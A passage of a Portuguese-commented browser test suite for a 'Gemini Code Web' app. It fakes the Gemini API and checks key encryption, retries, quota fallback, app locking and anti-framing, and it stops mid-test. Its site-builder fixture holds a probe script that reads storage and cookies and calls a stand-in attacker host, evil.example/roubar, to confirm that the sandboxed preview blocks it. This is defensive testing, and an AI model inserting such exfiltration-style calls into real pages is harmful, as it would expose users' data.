'use strict';
// v0.73.0: a versão web num Chrome/Chromium de verdade, com o Gemini de mentira (o fetch da página trocado só para o
// endereço do Google; a rede do teste não sai). v0.88.0: a versão web é o site do celular — o chat é a página principal,
// o app /web tem o criador de sites, a chave e os ajustes, e as outras páginas (estudo, xadrez, treino, design) falam com
// o Gemini pelo "servidor" que roda no próprio navegador (web-api.js). O que precisa valer:
//   - o que é só do celular não aparece; a chave entra pelo cartão do chat, a ruim é recusada e a boa fica só cifrada;
//   - a conversa: o erro passageiro repete sozinho, a resposta cortada continua de onde parou, o palavrão aparece
//     filtrado; o Ultra usa o pro pensando no máximo e cai para o flash sem cota (com o aviso); o modo contínuo segue em
//     outro modelo; desligado (nos Ajustes), o "Continuar de onde parou" segue depois do erro; recarregando, a conversa
//     volta (guardada e cifrada neste navegador);
//   - o criador de sites roda o site isolado; os ajustes valem no chat; apagar a chave apaga;
//   - o pedido melhorado vai junto; a conversa encerrada (a IA foi ofendida) continua travada depois de recarregar;
//   - a senha do app tranca todas as páginas (a sessão é da aba); a senha errada espera; "Esqueci a senha" apaga;
//   - o tutor do estudo faz cartões, o professor de xadrez recebe a análise do motor, o treino monta e anota (cifrado),
//     a IA do design mexe no quadro;
//   - v0.89.0: o Conselho faz cinco pedidos em JSON (sem ferramentas, sem o histórico e sem o Ultra) e o do relator; o
//     veredito nunca fica mais otimista do que a nota, fica guardado (volta ao recarregar) e o Parar no meio não guarda;
//   - nenhuma página sai para o lado no celular, e nenhuma abre dentro de outro site.
const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');

const HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'gemini-code-web-nav-'));
process.env.HOME = HOME;
process.env.USERPROFILE = HOME;

const test = require('node:test');
const assert = require('node:assert/strict');
const { Navegador, acharNavegador } = require('../src/navegador');
const wc = require('../src/webCommands');
const Seg = require('../src/site/publico/seguranca-nucleo');

const CHROME = acharNavegador();
const pular = CHROME ? false : 'nenhum Chrome/Chromium instalado';
const CHAVE_DA_ABA_WEB = 'gc-web-conversa'; // a conversa aberta desta aba (sessionStorage), como em web-api.js
test.after(() => fs.rmSync(HOME, { recursive: true, force: true }));

const CHAVE = `AIza${'Ab1_-'.repeat(7)}`;
const CHAVE_RUIM = `AIza${'R'.repeat(35)}`;
// v0.96.0: as imagens que o Nano Banana "faz" (PNGs de verdade): a final e um rascunho do pensamento, que não é o resultado
const PNG_DA_IA = require('../src/site/icones').icone(48);
const PNG_RASCUNHO = require('../src/site/icones').icone(16);
const COLETOR = 'window.__erros = []; addEventListener("error", (e) => __erros.push(String(e.message))); addEventListener("unhandledrejection", (e) => __erros.push(String((e.reason && e.reason.message) || e.reason)));';
// o Gemini de mentira: a lista de modelos e as respostas da fila (__respostas), em pedaços (um por leitura). A fila vive
// no sessionStorage da aba: ela passa de uma página para a outra, como a conversa.
const GEMINI_FALSO = `
window.__pedidos = []; window.__melhoras = []; window.__daPrevia = null;
const fila = (nome) => ({
  ler() { try { return JSON.parse(sessionStorage.getItem(nome) || '[]'); } catch { return []; } },
  tirar() { const f = this.ler(); const r = f.shift(); sessionStorage.setItem(nome, JSON.stringify(f)); return r; },
});
window.__fila = fila('__respostas');
addEventListener('message', (e) => { if (e.data && e.data.daPrevia) window.__daPrevia = e.data; });
const fetchDeVerdade = window.fetch.bind(window);
window.fetch = async (url, init = {}) => {
  const u = String(url);
  if (!u.startsWith('https://generativelanguage.googleapis.com/')) return fetchDeVerdade(url, init);
  const chave = new Headers(init.headers || {}).get('x-goog-api-key');
  window.__pedidos.push({ url: u, chave, corpo: init.body ? JSON.parse(init.body) : null });
  const json = (status, o) => new Response(JSON.stringify(o), { status, headers: { 'content-type': 'application/json' } });
  if (u.includes('/models?')) {
    if (chave === ${JSON.stringify(CHAVE_RUIM)}) return json(400, { error: { code: 400, message: 'API key not valid. Please pass a valid API key.' } });
    // v0.96.0: os de imagem também (uma chave de verdade lista todos); eles nunca entram na lista do chat
    return json(200, { models: [
      { name: 'models/gemini-3.6-flash', supportedGenerationMethods: ['generateContent'], outputTokenLimit: 65536 },
      { name: 'models/gemini-3.6-pro', supportedGenerationMethods: ['generateContent'], outputTokenLimit: 65536 },
      { name: 'models/gemini-nano-banana-3', supportedGenerationMethods: ['generateContent', 'countTokens'], outputTokenLimit: 32768 },
      { name: 'models/gemini-nano-banana-2.1', supportedGenerationMethods: ['generateContent'], outputTokenLimit: 32768 },
      { name: 'models/gemini-3.1-flash-image', supportedGenerationMethods: ['generateContent'], outputTokenLimit: 32768 },
    ] });
  }
  // v0.96.0: a foto (generateContent num modelo de imagem), da fila __imagens; vazia, o rascunho do pensamento, um texto e
  // a imagem final
  if (u.includes(':generateContent') && /banana|-image/.test(u)) {
    const im = fila('__imagens').tirar() || {};
    if (im.status) return json(im.status, im.corpo || {});
    if (im.texto) return json(200, { candidates: [{ content: { parts: [{ text: im.texto }] }, finishReason: 'STOP' }] });
    return json(200, { candidates: [{ content: { parts: [
      { inlineData: { mimeType: 'image/png', data: ${JSON.stringify(PNG_RASCUNHO.toString('base64'))} }, thought: true },
      { text: 'Aqui está a imagem.' },
      { inlineData: { mimeType: 'image/png', data: ${JSON.stringify(PNG_DA_IA.toString('base64'))} } },
    ] }, finishReason: 'STOP' }] });
  }
  // o "Melhorar o pedido" (generateContent, sem streaming) usa a fila __melhoras (vazia, ele não melhora nada)
  if (u.includes(':generateContent')) {
    const m = window.__melhoras.length ? window.__melhoras.shift() : { texto: '' };
    if (m.status) return json(m.status, m.corpo || {});
    return json(200, { candidates: [{ content: { parts: [{ text: m.texto }] }, finishReason: 'STOP' }] });
  }
  // v0.89.0: o Conselho — os pedidos vão em paralelo, então cada conselheiro (e o relator) responde pelo nome que está na
  // instrução, de __conselho (no sessionStorage, como a fila); "demora" segura a resposta (e o Parar interrompe)
  const corpo = window.__pedidos[window.__pedidos.length - 1].corpo;
  const sistema = corpo && corpo.systemInstruction ? corpo.systemInstruction.parts[0].text : '';
  let doConselho = null;
  try { doConselho = JSON.parse(sessionStorage.getItem('__conselho') || 'null'); } catch { doConselho = null; }
  let r;
  if (doConselho && /conselho que diz, com honestidade/.test(sistema)) {
    const quem = /^Você é "([^"]+)"/.exec(sistema);
    r = doConselho[quem ? quem[1] : 'relator'] || { sse: ['(sem resposta para este conselheiro)'] };
  } else r = window.__fila.tirar() || { sse: ['(sem resposta na fila)'] };
  if (r.demora) {
    await new Promise((ok, nao) => {
      const espera = setTimeout(ok, r.demora);
      if (init.signal) init.signal.addEventListener('abort', () => { clearTimeout(espera); nao(new DOMException('parado', 'AbortError')); }, { once: true });
    });
  }
  if (r.status) return json(r.status, r.corpo || {});
  const enc = new TextEncoder();
  const ev = (o) => enc.encode('data: ' + JSON.stringify(o) + '\\r\\n\\r\\n');
  let i = 0;
  return new Response(new ReadableStream({ pull(c) {
    // um pedaço é um texto ou, v0.96.0, { partes } (uma chamada de ferramenta, como o Gemini manda: inteira, num pedaço)
    if (i < r.sse.length) { const x = r.sse[i++]; c.enqueue(ev({ candidates: [{ content: { parts: typeof x === 'string' ? [{ text: x }] : x.partes } }] })); return; }
    if (r.cortar) { c.error(new TypeError('network error')); return; }
    c.enqueue(ev({ candidates: [{ content: { parts: [] }, finishReason: r.fim || 'STOP' }] })); c.close();
  } }), { status: 200, headers: { 'content-type': 'text/event-stream' } });
};
window.__falas = []; if (window.speechSynthesis) { speechSynthesis.speak = (u) => { __falas.push(u.text); }; speechSynthesis.cancel = () => {}; }
`;
// o site que a "IA" cria: conta para a página de cima o que conseguiu fazer lá dentro
const SITE = '```html\n<!doctype html><html><head><style>h1{color:#b45309}</style></head><body><h1>Padaria do João</h1><script>'
  + 'let arm = "acessou"; try { localStorage.setItem("x", "1"); } catch (e) { arm = "isolado"; }'
  + 'let cookie = "acessou"; try { document.cookie; } catch (e) { cookie = "isolado"; }'
  + 'fetch("https://evil.example/roubar").then(() => "saiu", () => "bloqueada").then((rede) => parent.postMessage({ daPrevia: true, h1: document.querySelector("h1").textContent, arm, cookie, rede }, "*"));'
  + '</script></body></html>\n```';

async function abrir(url, { largura = 1280, altura = 900, celular = false } = {}) {
  const nav = new Navegador({ executavel: CHROME, permitirLocal: true, navegacaoBarrada: () => null });
  await nav.iniciar();
  await nav.enviar('Emulation.setDeviceMetricsOverride', { width: largura, height: altura, deviceScaleFactor: 1, mobile: celular });
  await nav.enviar('Page.addScriptToEvaluateOnNewDocument', { source: COLETOR + GEMINI_FALSO });
  await nav.abrir(url);
  return nav;
}
async function js(nav, expr) {
  const r = await nav.enviar('Runtime.evaluate', { expression: expr, returnByValue: true, awaitPromise: true });
  if (r.exceptionDetails) throw new Error(`na página: ${(r.exceptionDetails.exception && r.exceptionDetails.exception.description) || r.exceptionDetails.text}`);
  return r.result ? r.result.value : undefined;
}
async function esperar(nav, expr, ms = 20000) {
  const fim = Date.now() + ms;
  while (Date.now() < fim) {
    try { if (await js(nav, expr)) return true; } catch { /* carregando */ }
    await new Promise((r) => setTimeout(r, 100));
  }
  throw new Error(`não aconteceu: ${expr}\nerros na página: ${await js(nav, 'JSON.stringify(window.__erros)').catch(() => '?')}`);
}
const texto = (nav, id) => js(nav, `document.getElementById(${JSON.stringify(id)}).textContent`);
const visivel = (nav, id) => js(nav, `!document.getElementById(${JSON.stringify(id)}).hidden`);
const clicar = (nav, id) => js(nav, `document.getElementById(${JSON.stringify(id)}).click()`);
const fila = (nav, ...respostas) => js(nav, `sessionStorage.setItem('__respostas', JSON.stringify([...window.__fila.ler(), ...${JSON.stringify(respostas)}]))`);
const pedidos = (nav) => js(nav, 'window.__pedidos.map((p) => ({ url: p.url, chave: p.chave, corpo: p.corpo }))');
const streams = async (nav, desde = 0) => (await pedidos(nav)).slice(desde).filter((p) => p.url.includes(':streamGenerateContent'));
const modelosDe = (ps) => ps.map((p) => /models\/(gemini-3\.6-(?:pro|flash)):/.exec(p.url)[1]);
/** Abre outra página na mesma aba e espera ela carregar (a fila do Gemini de mentira e a sessão da aba continuam). */
async function ir(nav, url) {
  assert.deepEqual(await js(nav, 'window.__erros'), [], `nenhum erro na página antes de sair dela (${await js(nav, 'location.pathname')})`);
  await js(nav, 'window.__paginaAntiga = true');
  await nav.abrir(url);
  await esperar(nav, '!window.__paginaAntiga && document.readyState === "complete"');
}
async function recarregar(nav) {
  await js(nav, 'window.__paginaAntiga = true; location.reload()');
  await esperar(nav, '!window.__paginaAntiga && document.readyState === "complete"');
}
// o chat: mandar, esperar a resposta terminar e ler as falas
const PRONTO = '!document.getElementById("app").dataset.ocupado && !document.querySelector(".msg-agente[aria-busy=true]")';
async function enviar(nav, t) {
  await js(nav, `document.getElementById('texto').value = ${JSON.stringify(t)}; document.getElementById('form').requestSubmit()`);
  await esperar(nav, 'Boolean(document.getElementById("app").dataset.ocupado)', 5000).catch(() => {});
  await esperar(nav, PRONTO, 60000);
}
const respostas = (nav) => js(nav, '[...document.querySelectorAll(".msg-agente .conteudo")].map((c) => c.innerText.trim())');
const alertas = (nav) => js(nav, '[...document.querySelectorAll(".msg-alerta")].map((li) => li.textContent)');
const lerBanco = (nav) => js(nav, `new Promise((ok) => { const r = indexedDB.open('gemini-code-web', 1); r.onsuccess = () => { const tx = r.result.transaction('cofre', 'readonly'); const c = tx.objectStore('cofre').get('chave'); const m = tx.objectStore('cofre').get('mestra'); tx.oncomplete = () => ok({ temChave: Boolean(c.result), claro: c.result ? new TextDecoder('latin1').decode(c.result.dados).includes('AIza') : false, extraivel: m.result ? m.result.extractable : null }); }; })`);
const lerLoja = (nav, loja, k) => js(nav, `new Promise((ok) => { const r = indexedDB.open('gemini-code-web', 1); r.onsuccess = () => { const tx = r.result.transaction(${JSON.stringify(loja)}, 'readonly'); const q = tx.objectStore(${JSON.stringify(loja)}).get(${JSON.stringify(k)}); tx.oncomplete = () => { const v = q.result; ok(v === undefined ? null : { cifrado: v && v.cifrado, claro: v && v.dados ? new TextDecoder('utf-8').decode(v.dados) : JSON.stringify(v), chaves: v && typeof v === 'object' ? Object.keys(v) : [] }); }; }; })`);
async function servir(t) {
  const srv = wc.criarServidor();
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  t.after(() => srv.close());
  return `http://127.0.0.1:${srv.address().port}`;
}
/** A chave pelo app (/web#chave), como a pessoa faz no menu "Chave e senha". */
async function guardarChave(nav, base) {
  if (await js(nav, 'location.pathname') !== '/web') await ir(nav, `${base}/web#chave`);
  await js(nav, 'document.querySelector(".aba[data-aba=chave]").click()');
  await js(nav, `document.getElementById('chave').value = ${JSON.stringify(CHAVE)}`);
  await clicar(nav, 'btn-guardar-chave');
  await esperar(nav, '/guardada e conferida com o Google/.test(document.getElementById("status").textContent)');
}

test('Gemini Code Web no navegador: o chat é a página principal — a chave pelo cartão, conversar (repetir, continuar, filtrar), Ultra, modo contínuo, Continuar, recarregar, criar site e apagar a chave', { skip: pular, timeout: 300000 }, async (t) => {
  const base = await servir(t);
  const nav = await abrir(`${base}/`);
  t.after(() => nav.fechar());
  await esperar(nav, 'Boolean(document.querySelector(".msg-chave input.chave-campo"))');
  assert.equal(await js(nav, 'document.title'), 'Gemini Code — chat');
  // o que é só do celular não aparece; o que é só da web, sim
  const some = (id) => `getComputedStyle(document.getElementById(${JSON.stringify(id)})).display === 'none' || document.getElementById(${JSON.stringify(id)}).hidden`;
  for (const id of ['btn-dia', 'btn-chaves', 'btn-biblia', 'btn-automacoes', 'link-plugins', 'btn-anexar']) assert.ok(await js(nav, some(id)), `${id} é só do celular`);
  // v0.99.0: o modo voz (o /voz da versão web) e o modo até terminar também rodam aqui
  for (const id of ['btn-criar-site', 'btn-chave-web', 'btn-ajustes-web', 'btn-modo-voz', 'btn-ate']) assert.ok(!(await js(nav, some(id))), `${id} aparece na versão web`);
  assert.equal(await js(nav, 'document.getElementById("btn-modo-voz").getAttribute("href")'), '/voz');
  assert.equal(await js(nav, 'document.getElementById("btn-chave-web").getAttribute("href")'), '/web#chave');

  // 1) a chave pelo cartão do chat: a ruim é recusada (nada guardado); a boa some da tela e fica só cifrada
  const cartao = (v) => js(nav, `(() => { const c = document.querySelector('.msg-chave input.chave-campo'); c.value = ${JSON.stringify(v)}; c.form.requestSubmit(); })()`);
  await cartao(CHAVE_RUIM);
  await esperar(nav, '/recusou essa chave/.test(document.querySelector(".msg-chave .chave-estado").textContent)');
  assert.equal((await lerBanco(nav)).temChave, false);
  assert.equal(await js(nav, 'document.querySelector(".msg-chave input.chave-campo").value'), '', 'o campo esvazia na hora (a chave não fica na página)');
  await cartao(CHAVE);
  await esperar(nav, '/Pronto! Chave conferida e salva/.test(document.querySelector(".msg-chave .chave-estado").textContent)');
  await esperar(nav, '!document.querySelector(".msg-chave")', 6000);
  assert.equal(await js(nav, `document.documentElement.outerHTML.includes(${JSON.stringify(CHAVE)}) || document.body.innerText.includes('AIzaAb1')`), false, 'a chave não está em lugar nenhum da página');
  assert.deepEqual(await lerBanco(nav), { temChave: true, claro: false, extraivel: false });

  // 2) conversar: o 503 repete sozinho; a resposta cortada no meio continua de onde parou; o palavrão aparece filtrado
  await fila(nav, { status: 503, corpo: { error: { message: 'The model is overloaded.' } } },
    { sse: ['Claro! Aqui vai ', 'a lista:\n\n- um', ' item'], cortar: true },
    { sse: ['\n- outro item\n\nE não, você não é um id', 'iota.'] });
  await enviar(nav, 'me dá uma lista de coisas');
  assert.equal((await respostas(nav)).at(-1), 'Claro! Aqui vai a lista:\n\num item\noutro item\n\nE não, você não é um i*****.');
  let ps = await streams(nav);
  assert.equal(ps.length, 3);
  assert.ok(ps.every((p) => p.chave === CHAVE && !p.url.includes(CHAVE) && p.url.startsWith('https://generativelanguage.googleapis.com/v1beta/models/gemini-3.6-flash:')), 'a chave no cabeçalho, nunca na URL');
  assert.deepEqual(ps.map((p) => p.corpo.contents.length), [1, 1, 3], 'o terceiro continua do que já veio');
  assert.equal(ps[2].corpo.contents[1].parts[0].text, 'Claro! Aqui vai a lista:\n\n- um item');
  assert.deepEqual(ps[0].corpo.safetySettings, Seg.configDeSeguranca('padrao'));
  assert.ok(ps[0].corpo.systemInstruction.parts[0].text.includes(Seg.REGRAS), 'as regras de conduta vão junto');
  assert.equal(ps[0].corpo.generationConfig, undefined, 'no normal, o modelo decide quanto pensa');
  // a conversa ficou guardada na lista do lado
  await esperar(nav, 'document.querySelectorAll("#lista-conversas .item-conversa").length === 1');
  // v0.99.0: as figurinhas do Tuim — a instrução vai junto e a marca vira desenho (um id inventado fica escrito)
  const Bic = require('../src/site/publico/bichinho-nucleo');
  assert.ok(ps[0].corpo.systemInstruction.parts[0].text.includes(Bic.INSTRUCAO_FIGURINHAS), 'a instrução das figurinhas vai junto');
  await fila(nav, { sse: ['Boa! [figurinha:parabens] [figurinha:naoexiste]'] });
  await enviar(nav, 'consegui!');
  await esperar(nav, 'document.querySelector(".msg-agente .figurinha svg.tuim-svg")');
  assert.equal(await js(nav, 'document.querySelector(".msg-agente .figurinha").getAttribute("aria-label")'), `Figurinha: ${Bic.FIGURINHAS.parabens.nome}`);
  assert.ok((await respostas(nav)).at(-1).includes('[figurinha:naoexiste]'), 'id que não existe fica escrito');
  assert.ok(await js(nav, 'document.querySelector(".msg-agente .figurinha svg").getBoundingClientRect().width > 20'));

  // 3) Ultra: o pro pensando no máximo; sem cota (limit: 0), cai para o flash pensando no máximo e avisa
  await clicar(nav, 'btn-ultra');
  assert.equal(await js(nav, 'document.getElementById("btn-ultra").getAttribute("aria-pressed")'), 'true');
  let antes = (await pedidos(nav)).length;
  await fila(nav, { status: 429, corpo: { error: { message: 'Quota exceeded for metric: generate_content_free_tier_requests, limit: 0, model: gemini-3.6-pro' } } }, { sse: ['Resposta pensada.'] });
  await enviar(nav, 'pensa bem nisso aqui');
  ps = await streams(nav, antes);
  assert.deepEqual(modelosDe(ps), ['gemini-3.6-pro', 'gemini-3.6-flash']);
  for (const p of ps) assert.deepEqual(p.corpo.generationConfig, { thinkingConfig: { thinkingLevel: 'high' }, maxOutputTokens: 65536 });
  assert.match((await alertas(nav)).at(-1), /gemini-3\.6-pro não tem cota na sua chave: usei o gemini-3\.6-flash, pensando no máximo/);
  assert.equal((await respostas(nav)).at(-1), 'Resposta pensada.');
  // o modo contínuo deixa de lado o pro sem cota: o próximo pedido Ultra nem tenta (não gasta um pedido)
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Direto no flash.'] });
  await enviar(nav, 'e agora, o que acha?');
  assert.deepEqual(modelosDe(await streams(nav, antes)), ['gemini-3.6-flash']);
  // mexer no Ultra é pedir outra tentativa: o pro volta a ser tentado. A cota do dia do pro acabou (o Google pede "tente
  // em 33 s", mas ela só volta à meia-noite do horário do Pacífico): sem esperar, cai para o flash e avisa
  await clicar(nav, 'btn-ultra');
  await clicar(nav, 'btn-ultra');
  antes = (await pedidos(nav)).length;
  await fila(nav, { status: 429, corpo: { error: { code: 429, status: 'RESOURCE_EXHAUSTED', message: 'Quota exceeded for metric: generate_content_free_tier_requests, limit: 50, model: gemini-3.6-pro. Please retry in 33s.', details: [
    { '@type': 'type.googleapis.com/google.rpc.QuotaFailure', violations: [{ quotaId: 'GenerateRequestsPerDayPerProjectPerModel-FreeTier', quotaValue: '50' }] },
    { '@type': 'type.googleapis.com/google.rpc.RetryInfo', retryDelay: '33s' }] } } }, { sse: ['Resposta do dia.'] });
  const inicio = Date.now();
  await enviar(nav, 'pensa de novo com calma');
  assert.ok(Date.now() - inicio < 20000, 'não esperou os 33 s');
  assert.deepEqual(modelosDe(await streams(nav, antes)), ['gemini-3.6-pro', 'gemini-3.6-flash']);
  assert.match((await alertas(nav)).at(-1), /A cota do dia do gemini-3\.6-pro acabou: usei o gemini-3\.6-flash, pensando no máximo/);
  await clicar(nav, 'btn-ultra');

  // 4) o modo contínuo (ligado por padrão): a resposta corta e, ao continuar, a cota do flash acaba — o mesmo pedido
  // segue no pro, de onde parou, com o aviso
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Começo da resposta'], cortar: true }, { status: 429, corpo: { error: { message: 'Resource exhausted' } } }, { sse: [', e o pro termina.'] });
  await enviar(nav, 'explica com calma o assunto');
  assert.equal((await respostas(nav)).at(-1), 'Começo da resposta, e o pro termina.');
  ps = await streams(nav, antes);
  assert.deepEqual(modelosDe(ps), ['gemini-3.6-flash', 'gemini-3.6-flash', 'gemini-3.6-pro']);
  assert.equal(ps[2].corpo.contents.at(-2).parts[0].text, 'Começo da resposta', 'o pro continua do que já veio');
  assert.match(ps[2].corpo.contents.at(-1).parts[0].text, /^A sua resposta foi cortada .*Continue exatamente de onde parou/);
  assert.match((await alertas(nav)).at(-1), /O gemini-3\.6-flash parou: a cota dele acabou por agora\. Continuando com o gemini-3\.6-pro\./);
  assert.equal(await js(nav, 'document.querySelectorAll(".msg-continuar").length'), 0);

  // com o modo contínuo desligado (Ajustes, no app), o erro que não passa sozinho para a resposta, e o "Continuar de
  // onde parou" segue
  await ir(nav, `${base}/web#ajustes`);
  await clicar(nav, 'continuo');
  assert.match(await texto(nav, 'status'), /Modo contínuo: desligado/);
  await ir(nav, `${base}/`);
  await esperar(nav, 'document.querySelectorAll(".msg-agente").length === 6');
  assert.equal(await js(nav, 'document.querySelectorAll(".msg-voce").length'), 6, 'a conversa voltou (guardada neste navegador)');
  assert.ok(await js(nav, 'document.querySelector(".msg-agente .figurinha svg.tuim-svg")'), 'a figurinha guardada volta desenhada');
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: ['Começo da resposta'], cortar: true }, { status: 429, corpo: { error: { message: 'Resource exhausted' } } });
  await enviar(nav, 'explica devagar o resto');
  assert.match(await js(nav, '[...document.querySelectorAll(".msg-agente .erro-msg")].at(-1).textContent'), /A cota da sua chave acabou por agora/i);
  assert.ok((await streams(nav, antes)).every((p) => p.url.includes('/gemini-3.6-flash:')), 'desligado, não troca de modelo');
  await esperar(nav, 'Boolean(document.querySelector(".msg-continuar button"))');
  await fila(nav, { sse: [', e o fim.'] });
  await js(nav, 'document.querySelector(".msg-continuar button").click()');
  await esperar(nav, PRONTO, 30000);
  await esperar(nav, '[...document.querySelectorAll(".msg-agente .conteudo")].at(-1).innerText.trim() === ", e o fim."');
  const ultimo = (await streams(nav)).at(-1).corpo.contents;
  assert.deepEqual(ultimo.slice(-3).map((c) => [c.role, c.parts[0].text]), [['user', 'explica devagar o resto'], ['model', 'Começo da resposta'], ['user', 'Continue de onde parou.']], 'a IA vê o que já tinha vindo');
  // recarregando, a conversa volta (do armazenamento cifrado deste navegador)
  await recarregar(nav);
  await esperar(nav, 'document.querySelectorAll(".msg-agente").length === 8');
  assert.equal(await js(nav, 'document.querySelectorAll(".msg-voce").length'), 8);

  // 5) criar site (o app): a prévia roda o código isolada (sem o armazenamento do app, sem rede); pedir mudança e voltar
  await ir(nav, `${base}/web#site`);
  await fila(nav, { sse: [SITE.slice(0, 40), SITE.slice(40)] });
  await js(nav, 'document.getElementById("site-pedido").value = "site da padaria"; document.getElementById("form-site").requestSubmit()');
  await esperar(nav, 'window.__daPrevia !== null', 30000);
  assert.deepEqual(await js(nav, 'window.__daPrevia'), { daPrevia: true, h1: 'Padaria do João', arm: 'isolado', cookie: 'isolado', rede: 'bloqueada' });
  assert.equal(await js(nav, 'document.getElementById("site-previa").getAttribute("sandbox")'), 'allow-scripts');
  assert.match(await texto(nav, 'site-versao'), /^Versão 1 · \d+ KB$/);
  assert.match((await pedidos(nav)).at(-1).corpo.systemInstruction.parts[0].text, /Nunca crie uma página que imite um banco/);
  await js(nav, 'window.__daPrevia = null');
  await fila(nav, { sse: [SITE.replace('Padaria do João', 'Padaria Azul')] });
  await js(nav, 'document.getElementById("site-mudanca").value = "muda o nome"; document.getElementById("form-mudar").requestSubmit()');
  await esperar(nav, 'window.__daPrevia !== null && window.__daPrevia.h1 === "Padaria Azul"', 30000);
  assert.match((await pedidos(nav)).at(-1).corpo.contents[0].parts[0].text, /^Este é o site atual:\n```html\n<!doctype html><html><head>[\s\S]*Padaria do João[\s\S]*muda o nome$/);
  await js(nav, 'window.__daPrevia = null');
  await clicar(nav, 'site-desfazer');
  await esperar(nav, 'window.__daPrevia !== null && window.__daPrevia.h1 === "Padaria do João"');
  assert.match(await texto(nav, 'site-versao'), /^Versão 1 /);

  // 6) ajustes: os modelos da chave na lista; a segurança "família" e o modo contínuo de volta valem no chat
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  assert.deepEqual(await js(nav, '[...document.querySelectorAll("#modelo-ultra option")].map((o) => o.textContent)'), ['Automático (gemini-3.6-pro)', 'gemini-3.6-flash', 'gemini-3.6-pro']);
  await js(nav, 'document.querySelector("input[name=seguranca][value=familia]").click()');
  await clicar(nav, 'continuo');
  assert.match(await texto(nav, 'status'), /Modo contínuo: ligado/);
  await ir(nav, `${base}/`);
  await esperar(nav, 'document.querySelectorAll(".msg-agente").length === 8');
  await fila(nav, { sse: ['ok'] });
  await enviar(nav, 'oi de novo, tudo bem?');
  assert.deepEqual((await streams(nav)).at(-1).corpo.safetySettings, Seg.configDeSeguranca('familia'));

  // 7) apagar a chave (no app): dois toques; depois, nada guardado, e o chat pede a chave de novo
  await ir(nav, `${base}/web#chave`);
  await clicar(nav, 'btn-apagar-chave');
  assert.match(await texto(nav, 'btn-apagar-chave'), /Toque de novo/);
  assert.equal((await lerBanco(nav)).temChave, true, 'um toque só não apaga');
  await clicar(nav, 'btn-apagar-chave');
  await esperar(nav, '/Nenhuma chave guardada/.test(document.getElementById("chave-estado").textContent)');
  assert.equal((await lerBanco(nav)).temChave, false);
  await ir(nav, `${base}/`);
  await esperar(nav, 'Boolean(document.querySelector(".msg-chave input.chave-campo"))');
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

test('Gemini Code Web no celular: nenhuma página sai para o lado, e nenhuma abre dentro de outro site', { skip: pular, timeout: 120000 }, async (t) => {
  const base = await servir(t);
  const cel = await abrir(`${base}/`, { largura: 390, altura: 844, celular: true });
  t.after(() => cel.fechar());
  for (const caminho of ['/', '/estudo', '/xadrez', '/musica', '/treino', '/design', '/bichinho', '/voz', '/web']) {
    if (caminho !== '/') await ir(cel, `${base}${caminho}`);
    await esperar(cel, 'document.readyState === "complete"');
    await new Promise((r) => setTimeout(r, 300));
    assert.ok(await js(cel, 'document.documentElement.scrollWidth <= 390'), `${caminho} não sai para o lado`);
    assert.equal(await js(cel, 'Boolean(document.querySelector(".trava-web"))'), false, `${caminho}: sem senha, nada cobre a página`);
  }
  for (const aba of ['site', 'chave', 'ajustes']) {
    await js(cel, `document.querySelector(".aba[data-aba=${aba}]").click()`);
    assert.ok(await js(cel, 'document.documentElement.scrollWidth <= 390'), `a aba ${aba} não sai para o lado`);
  }
  assert.deepEqual(await js(cel, 'window.__erros'), []);

  // hospedado sem os cabeçalhos (o GitHub Pages): dentro da página de outro site, cada página fica coberta e inerte, só
  // com o link que abre direto
  const arquivos = wc.arquivosDaWeb();
  const semCabecalhos = http.createServer((req, res) => {
    const caminho = new URL(req.url, 'http://x').pathname;
    if (caminho.startsWith('/moldura')) {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' });
      res.end(`<!doctype html><title>outro site</title><iframe src="${caminho.slice('/moldura'.length) || '/'}" width="360" height="600"></iframe>`);
      return;
    }
    const nome = wc.arquivoDoEndereco(arquivos, caminho);
    if (!nome) { res.writeHead(404); res.end(); return; }
    const tipo = { html: 'text/html; charset=utf-8', js: 'text/javascript', css: 'text/css', png: 'image/png', webmanifest: 'application/manifest+json' }[nome.split('.').pop()];
    res.writeHead(200, { 'content-type': tipo });
    res.end(arquivos[nome]);
  });
  await new Promise((r) => semCabecalhos.listen(0, '127.0.0.1', r));
  t.after(() => semCabecalhos.close());
  const fora = `http://127.0.0.1:${semCabecalhos.address().port}`;
  for (const caminho of ['/', '/estudo', '/xadrez', '/treino', '/design', '/bichinho', '/voz', '/web']) {
    await ir(cel, `${fora}/moldura${caminho}`);
    const dentro = 'document.querySelector("iframe").contentDocument';
    await esperar(cel, `${dentro} && ${dentro}.readyState === "complete" && /só abre direto no endereço dele/.test(${dentro}.body.innerText)`);
    const r = await js(cel, `(() => { const d = ${dentro}; const a = [...d.querySelectorAll('a')].find((x) => x.textContent === 'Abrir direto'); return { alvo: a && a.target, href: a && a.getAttribute('href'), inertes: [...d.body.children].filter((n) => !n.contains(a) && n.tagName !== 'SCRIPT').every((n) => n.inert || ${JSON.stringify(caminho)} === '/web') }; })()`);
    assert.equal(r.alvo, '_top', caminho);
    assert.ok(r.href.endsWith(caminho), caminho);
    assert.ok(r.inertes, `${caminho}: o resto da página fica inerte`);
  }
});

test('Gemini Code Web no navegador: o pedido melhorado vai junto, a conversa encerrada trava (também depois de recarregar), e a senha do app tranca todas as páginas', { skip: pular, timeout: 300000 }, async (t) => {
  const Mel = require('../src/site/publico/melhorar-nucleo');
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await ir(nav, `${base}/`);
  await esperar(nav, 'document.readyState === "complete" && !document.querySelector(".msg-chave")');

  // 1) melhorar o pedido: a fala mostra o original; o melhorado fica embaixo (fechado); a IA recebe os dois
  const MELHORADO = 'Explique em 3 passos curtos como fazer café coado, com as medidas de pó e água.';
  await js(nav, `window.__melhoras.push({ texto: ${JSON.stringify(MELHORADO)} })`);
  await fila(nav, { sse: ['Passo 1: ferva a água.'] });
  await enviar(nav, 'como faz café coado');
  assert.equal(await js(nav, 'document.querySelector(".msg-voce .balao").textContent'), 'como faz café coado');
  assert.equal(await js(nav, 'document.querySelector(".msg-voce details.melhorado p").textContent'), MELHORADO);
  assert.equal(await js(nav, 'document.querySelector("details.melhorado").open'), false, 'fechado: a conversa fica limpa');
